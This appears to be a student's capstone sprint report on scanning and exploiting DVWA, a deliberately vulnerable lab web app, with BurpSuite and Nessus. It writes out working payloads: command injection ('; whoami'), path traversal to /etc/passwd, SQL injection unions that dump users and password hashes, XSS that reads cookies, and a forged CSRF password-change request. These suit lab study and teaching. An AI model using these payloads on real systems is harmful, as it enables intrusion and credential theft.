# Deliverable Statement:
* Sprint 3 is continuing to use BurpSuite and also exploring DVWA. Nessus may also be used again.

# Objectives:
* Continue exploring BurpSuite on DVWA
* Begin exploring DVWA and exploiting it
* Continue using Nessus on DVWA
* (Blank for now)
* Documentation
* Demo

# Tasks:
* [Project Board](https://github.com/bgates17/CCC-410-Capstone/projects/3)

# BurpSuite on DVWA:
* For reference, DVWA Security was set to "low"
## Scan With Credentials
* I had previously done a scan using Burp on DVWA however I didn't give the credentials to log into DVWA so the scan came up short
* You can add credentials to the scan using the "application login" tab. (admin/password)
### Results
* 6 High Severity Vulnerabilities
* 22 Medium Severity Vulnerabilities
* 5 Low Severity Vulnerabilities
* 117 Informational Vulnerabilities
### Key Information From Scan
* Cleartext submission of "password" as the password in /brute file path
* Numerous XSS issues
* Lots of informational issues that could be used to exploit
## Proxy on DVWA
* Using the proxy tab like in sprint 2, we can see some issues with DVWA
* Browsing to HTTP://192.168.1.62/DVWA
### Results
* I can log in using admin credentials, however, Burp can get the username and password by intercepting the unencrypted packet
* Burp can also intercept anything happening on the web page. I logged in using brute force and Burp Proxy got the credentials.

# Nessus on DVWA:
## Policy
* I created a policy within Nessus to use the DVWA credentials to actually access the website
* Full configuration of the credential form for HTTP below:
```
Authentication method = HTTP login form
Username = admin
Password = password
Login Page = /DVWA/login.php
Login Submission Page = /DVWA/login.php
Login Parameters = username=%USER%&password=%PASS%&Login=Login
Check Authentication Page = /DVWA/index.php
Regex to Verify = WARNING!
Login Method = POST
```
## Scan
* I then created a scan using the policy I created above
### Results
```
SQL Injection
XML Injection
HTTP Header Injection
Cookie Injection
XSS
SSL
Path Traversal with CGI
XSRF
```

# Exploiting DVWA:
## Brute Force
* Using the information from the Burp Scan, we know the password is "password"
* After a few guesses, I figured out the username was "admin"
* John the Ripper or hydra could be used to find credentials if they weren't as easily guessable
### Results
```
Username = admin
Password = password
```
## Command Injection
* You can end the ping line by inputting a semi-colon and then adding something after it (ex. "; whoami)
* This means you can find out information with whatever privileges the website has
### Results
```
whoami = www-data
hostname = kali
ip addr = 192.168.1.62/24
ls = help, index.php, and source
ls ../../../../../../ = etc, bin, root, var, usr, and other good directories
```
## CSRF
* We can change the password for our user on this tab
* Using burp we can intercept the request packet to get more information about the GET request
* The request can be used to change the password of a user if they clicked on something that sent this request
### Results
``` 
GET /DVWA/vulnerabilities/csrf/?password_new=123&password_conf=123&change=change HTTP/1.1
```
## File Inclusion
* On this page we can see that the URL says what page is being looked at (ex. "192.168.1.62/DVWA/vulnerabilities/fi/?page=include.php")
* We can change the "include.php" to any other page we want to look at (ex. file1.php)
* Let's find a page with some useful information on it
* We can use the command injection from earlier to find directories of interest
### Results
```
192.168.1.62/DVWA/vulnerabilities/fi/?page=../../../../../../etc/passwd
192.168.1.62/DVWA/vulnerabilities/fi/?page=../../../../../../proc/version
```
## File Upload
* This module was skipped because PHP module GD was not installed on my server
## Insecure CAPTCHA
* This module was also skipped because there was no API key on the server
## SQL Injection
* We can type in numbers to see different users which means we may be able to get more information
* The following results can be used to get different pieces of information
* This includes all the users, the system hostname, the hashed passwords of users, and the passwd file contents
### Results
```
a' OR ''=';
' union select null,@@hostname #
' union select null,concat(first_name,0x0a,password) from users #
' union all select load_file('/etc/passwd'),null #
```
## XSS (Reflected)
* We can try typing in a basic XSS command such as ("<script> alert("Hacked") </script>")
* A popup will show with the value set in the alert. We can use this to try to get information from the application
* Below is a command to get the session cookie from the application
### Results
```
<script> alert("Hacked") </script>
<script> alert(document.cookie) </script>
```
# Sources:
* https://owasp.org/www-pdf-archive/Web_Application_Vul_Testing_with_Nessus_2012.02.01.pdf (Page 82-122)